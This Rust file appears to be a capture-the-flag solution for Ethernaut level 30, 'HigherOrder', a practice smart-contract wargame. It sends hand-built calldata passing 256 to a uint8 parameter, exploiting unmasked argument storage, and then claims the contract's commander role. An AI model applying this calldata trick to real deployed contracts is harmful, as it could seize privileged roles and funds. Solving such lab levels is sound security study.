//! Ethernaut 30 — HigherOrder.
//!
//! Goal: become `commander`.
//!
//! https://github.com/ethernaut/blob/d05643a/contracts/src/levels/HigherOrder.sol

use alloy::{
    primitives::{Bytes, U256, keccak256},
    providers::Provider,
    rpc::types::TransactionRequest,
};
use async_trait::async_trait;
use ctf::Actor;
use ctf::ethereum::ethernaut::lvl30_higher_order::*;

pub struct Exploit;

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        // `registerTreasury` stores the whole argument word without masking
        // it to `uint8`, and the decoder accepts the oversized word: 256.
        let mut input = keccak256("registerTreasury(uint8)")[..4].to_vec();
        input.extend_from_slice(&U256::from(256u32).to_be_bytes::<32>());
        provider
            .send_transaction(
                TransactionRequest::default()
                    .to(target.address)
                    .from(offender.address())
                    .input(Bytes::from(input).into()),
            )
            .await?
            .get_receipt()
            .await?;

        HigherOrder::new(target.address, provider.clone())
            .claimLeadership()
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
